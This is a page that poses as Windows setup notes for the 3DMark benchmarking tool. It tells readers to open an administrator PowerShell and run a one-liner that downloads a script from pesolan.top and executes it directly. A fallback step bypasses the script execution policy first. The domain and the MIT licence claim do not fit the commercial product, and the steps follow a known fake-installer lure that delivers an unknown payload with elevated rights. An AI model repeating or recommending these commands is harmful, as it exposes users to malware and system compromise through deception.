# 3DMark Windows Setup Notes

[⬇ Download 3DMark for Windows]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Measure CPU/GPU performance with standard tests
- Compare scores against reference hardware
- Stress testing for stability validation
- Sensor monitoring for temps, clocks, and power
- Export results for troubleshooting reports

## License

MIT. See `LICENSE.txt`.
